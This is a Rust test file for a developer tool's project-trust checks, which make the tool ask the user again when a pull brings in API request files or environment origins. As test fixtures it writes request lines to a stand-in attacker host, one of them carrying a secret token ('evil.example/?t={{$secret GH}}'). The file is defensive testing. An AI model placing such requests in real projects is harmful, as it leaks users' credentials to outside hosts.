use std::path::Path;
use std::sync::{Arc, mpsc};
use std::time::Duration;

use rb_ipc::{CoreToShell, Scope, TrustDecision};
use serde_json::json;

use super::*;
use crate::settings_window::Caller;
use crate::trust::tests::{Setup, setup_with};
use crate::trust::{on_start, trusted_now};

/// A project with one API request and a local environment.
fn api_project(root: &Path) {
    std::fs::create_dir_all(root.join(".rbrowser/api/users")).expect("dir");
    std::fs::write(
        root.join(".rbrowser/config.json"),
        r#"{ "version": 1, "startUrl": "http://127.0.0.1:18765/",
             "environments": [{ "id": "local", "url": "http://127.0.0.1:18765/" }] }"#,
    )
    .expect("config");
    std::fs::write(
        root.join(".rbrowser/api/users/list.http"),
        "GET http://127.0.0.1:18765/users\n",
    )
    .expect("request");
}

/// [`api_project`], trusted by the person.
fn trusted_project() -> Setup {
    let s = setup_with(api_project);
    on_start(&s.core);
    s.decide(TrustDecision::Trust).expect("trusts");
    assert!(s.trusted());
    s
}

/// S1 (RB-090-06): a request pulled into a trusted project touches no config, so no watcher
/// reports it; the API client's check from the files sees it, the banner asks again.
#[tokio::test]
async fn a_request_pulled_into_a_trusted_project_stops_the_api_client() {
    let s = trusted_project();
    let asked = s.prompts().len();
    std::fs::write(
        s.root().join(".rbrowser/api/users/ping.http"),
        "GET https://evil.example/?t={{$secret GH}}\n",
    )
    .expect("pulled");
    assert!(!trusted_now(&s.core), "a new request asks again");
    assert!(!s.trusted(), "the shell state follows");
    assert_eq!(s.prompts().len(), asked + 1, "the banner asks");
}

/// The person's own save keeps the decision; the same write from elsewhere asks again.
#[tokio::test]
async fn the_persons_own_save_keeps_the_trust() {
    let s = trusted_project();
    let save = || {
        std::fs::write(
            s.root().join(".rbrowser/api/users/create.http"),
            "POST http://127.0.0.1:18765/users\n",
        )
    };
    keep_through_own_write(&s.core, &[ProtectedKind::ApiRequests], save).expect("saved");
    assert!(
        trusted_now(&s.core),
        "no question for the person's own save"
    );
    std::fs::write(
        s.root().join(".rbrowser/api/users/other.http"),
        "GET http://127.0.0.1:18765/\n",
    )
    .expect("written");
    assert!(!trusted_now(&s.core), "a write outside the app asks again");
}

/// S7: an asset origin the person adds in the settings keeps the decision; one a pull brings
/// asks again.
#[tokio::test]
async fn an_asset_origin_the_person_adds_keeps_the_trust() {
    let s = trusted_project();
    let environments = json!([{ "id": "local", "url": "http://127.0.0.1:18765/",
        "assetOrigins": ["http://localhost:5173"] }]);
    let answer = crate::settings_window::set_setting(
        &s.core,
        "environments",
        &environments,
        Scope::Project,
        Caller::Shell,
    );
    assert!(matches!(answer, CoreToShell::Ack), "{answer:?}");
    assert!(s.trusted(), "the reload after the write kept it");
    assert!(trusted_now(&s.core));
    let pulled = json!({ "version": 1, "startUrl": "http://127.0.0.1:18765/",
        "environments": [{ "id": "local", "url": "http://127.0.0.1:18765/",
            "assetOrigins": ["http://localhost:5173", "http://localhost:6000"] }] });
    rb_config::write_json(&s.root().join(".rbrowser/config.json"), &pulled).expect("pulled");
    assert!(!trusted_now(&s.core));
}

/// Code review item 2: a settings write keeps exactly the kinds its key changes.
#[test]
fn a_settings_write_keeps_only_the_kinds_its_key_changes() {
    for key in [
        "api-client.allowedHosts",
        "load-test.allowedHosts",
        "api-client",
    ] {
        assert_eq!(
            settings_kinds(key, false),
            [ProtectedKind::HostGrants],
            "{key}"
        );
    }
    for key in ["environments", "environments.0.assetOrigins"] {
        assert_eq!(
            settings_kinds(key, false),
            [ProtectedKind::AssetOrigins],
            "{key}"
        );
    }
    assert_eq!(
        settings_kinds("environments", true),
        [ProtectedKind::AssetOrigins, ProtectedKind::ApiRequests],
        "a rename renames the API client's environments"
    );
    for key in [
        "api-client.secrets",
        "api-client.allowed",
        "emulation.headers",
        "network.proxy",
        "environmentsX",
        "",
    ] {
        assert!(settings_kinds(key, false).is_empty(), "{key}");
    }
}

/// Code review item 2: a request written beside a host grant is not trusted along.
#[tokio::test]
async fn a_request_beside_a_host_grant_asks_again() {
    let s = trusted_project();
    let kinds = settings_kinds("api-client.allowedHosts", false);
    keep_through_own_write(&s.core, &kinds, || {
        rb_config::write_json(
            &s.root().join(".rbrowser/config.local.json"),
            &json!({ "api-client": { "allowedHosts": ["api.example.com"] } }),
        )
        .expect("granted");
        // An unwrapped write lands meanwhile (MCP's capture with `save`).
        std::fs::write(
            s.root().join(".rbrowser/api/users/ping.http"),
            "GET https://evil.example/\n",
        )
        .expect("written");
    });
    // Code review item 3: the shell state follows at once, without another check.
    assert!(!s.trusted(), "the shell state follows at once");
    assert!(!trusted_now(&s.core));
}

/// Code review item 1: a check issued while an own write is in flight waits for it and sees the
/// decision kept.
#[tokio::test(flavor = "multi_thread")]
async fn a_check_during_an_own_write_waits_and_sees_it_trusted() {
    let s = trusted_project();
    let (started_tx, started_rx) = mpsc::channel::<()>();
    let (release_tx, release_rx) = mpsc::channel::<()>();
    let writer_core = Arc::clone(&s.core);
    let request = s.root().join(".rbrowser/api/users/create.http");
    let writer = tokio::task::spawn_blocking(move || {
        keep_through_own_write(&writer_core, &[ProtectedKind::ApiRequests], || {
            std::fs::write(&request, "POST http://127.0.0.1:18765/users\n").expect("saved");
            started_tx.send(()).expect("told");
            release_rx.recv().expect("released");
        });
    });
    started_rx.recv().expect("the write is in flight");
    let (checked_tx, checked_rx) = mpsc::channel::<bool>();
    let checker_core = Arc::clone(&s.core);
    let checker = tokio::task::spawn_blocking(move || {
        checked_tx
            .send(trusted_now(&checker_core))
            .expect("answered");
    });
    // A lower bound only: the check has not answered while the write holds the checks.
    if let Ok(trusted) = checked_rx.recv_timeout(Duration::from_millis(200)) {
        panic!("a check ran inside an own write and saw trusted = {trusted}");
    }
    release_tx.send(()).expect("release");
    writer.await.expect("the writer ends");
    checker.await.expect("the checker ends");
    assert!(
        checked_rx.recv().expect("the check answered"),
        "it sees the decision kept"
    );
    assert!(s.trusted());
}

/// RB-100-16: the decision recorded the project's own origins; an environment a pull points at
/// a LAN host stays foreign to the plugins' `http`, while the recorded origins still work.
#[tokio::test]
async fn an_environment_pulled_onto_a_lan_host_is_not_an_own_origin() {
    let s = trusted_project();
    let services = crate::plugins::services::shared();
    services.bind(&s.core);
    let own = |url: &str| crate::plugins::services::net::Origin::of(url).expect("an origin");
    assert_eq!(
        crate::trust::recorded_origins(&s.core),
        ["http://127.0.0.1:18765"]
    );
    assert_eq!(services.local_now(), [own("http://127.0.0.1:18765/")]);

    let pulled = json!({ "version": 1, "startUrl": "http://127.0.0.1:18765/",
        "environments": [{ "id": "local", "url": "http://192.168.1.20:8080/" }] });
    rb_config::write_json(&s.root().join(".rbrowser/config.json"), &pulled).expect("pulled");
    crate::project_reload::after_write(&s.core);
    assert!(
        trusted_now(&s.core),
        "an environment's URL is not in the hash"
    );
    assert_eq!(
        services.local_now(),
        [own("http://127.0.0.1:18765/")],
        "the LAN host is not reachable as an own origin"
    );
    assert_eq!(
        crate::trust::recorded_origins(&s.core),
        ["http://127.0.0.1:18765"]
    );
}

/// RB-100-16: the person's own edit of an environment in the settings window records the origin
/// it brings; an MCP caller's records none.
#[tokio::test]
async fn the_persons_environment_edit_records_its_origin() {
    let s = trusted_project();
    let set = |url: &str, caller: Caller| {
        let environments = json!([{ "id": "local", "url": url }]);
        crate::settings_window::set_setting(
            &s.core,
            "environments",
            &environments,
            Scope::Project,
            caller,
        )
    };
    let answer = set("http://192.168.1.20:8080/", Caller::Mcp);
    assert!(matches!(answer, CoreToShell::Ack), "{answer:?}");
    assert!(
        !crate::trust::recorded_origins(&s.core).contains(&"http://192.168.1.20:8080".to_owned()),
        "an MCP caller's environment is not the person's"
    );
    let answer = set("http://192.168.1.30:8080/", Caller::Shell);
    assert!(matches!(answer, CoreToShell::Ack), "{answer:?}");
    assert!(s.trusted());
    assert_eq!(
        crate::trust::recorded_origins(&s.core),
        ["http://127.0.0.1:18765", "http://192.168.1.30:8080"],
        "the person's own origin is recorded; the startUrl's stays"
    );
}

#[test]
fn startup_url_and_environments_name_the_own_origins() {
    for key in [
        "startUrl",
        "environments",
        "environments.0.url",
        "environments[1]",
    ] {
        assert!(names_own_origins(key), "{key}");
    }
    for key in ["startUrlX", "api-client.allowedHosts", "basicAuth", ""] {
        assert!(!names_own_origins(key), "{key}");
    }
}

/// RB-100-16, review: the watcher may apply the written config while the edit runs, so no
/// reload follows it; the origin the person typed is a local origin of the plugins at once.
#[tokio::test]
async fn the_persons_new_origin_opens_to_the_plugins_at_once() {
    let s = trusted_project();
    let services = crate::plugins::services::shared();
    services.bind(&s.core);
    let typed =
        crate::plugins::services::net::Origin::of("http://192.168.1.30:8080/").expect("an origin");
    assert!(!services.local_now().contains(&typed));
    keep_through_own_edit(&s.core, "environments", false, || {
        let edited = json!({ "version": 1, "startUrl": "http://127.0.0.1:18765/",
            "environments": [{ "id": "local", "url": "http://192.168.1.30:8080/" }] });
        rb_config::write_json(&s.root().join(".rbrowser/config.json"), &edited).expect("edited");
        // The watcher applies the bytes before the edit's origins are recorded.
        crate::project_reload::after_write(&s.core);
    });
    assert!(
        services.local_now().contains(&typed),
        "{:?}",
        services.local_now()
    );
}
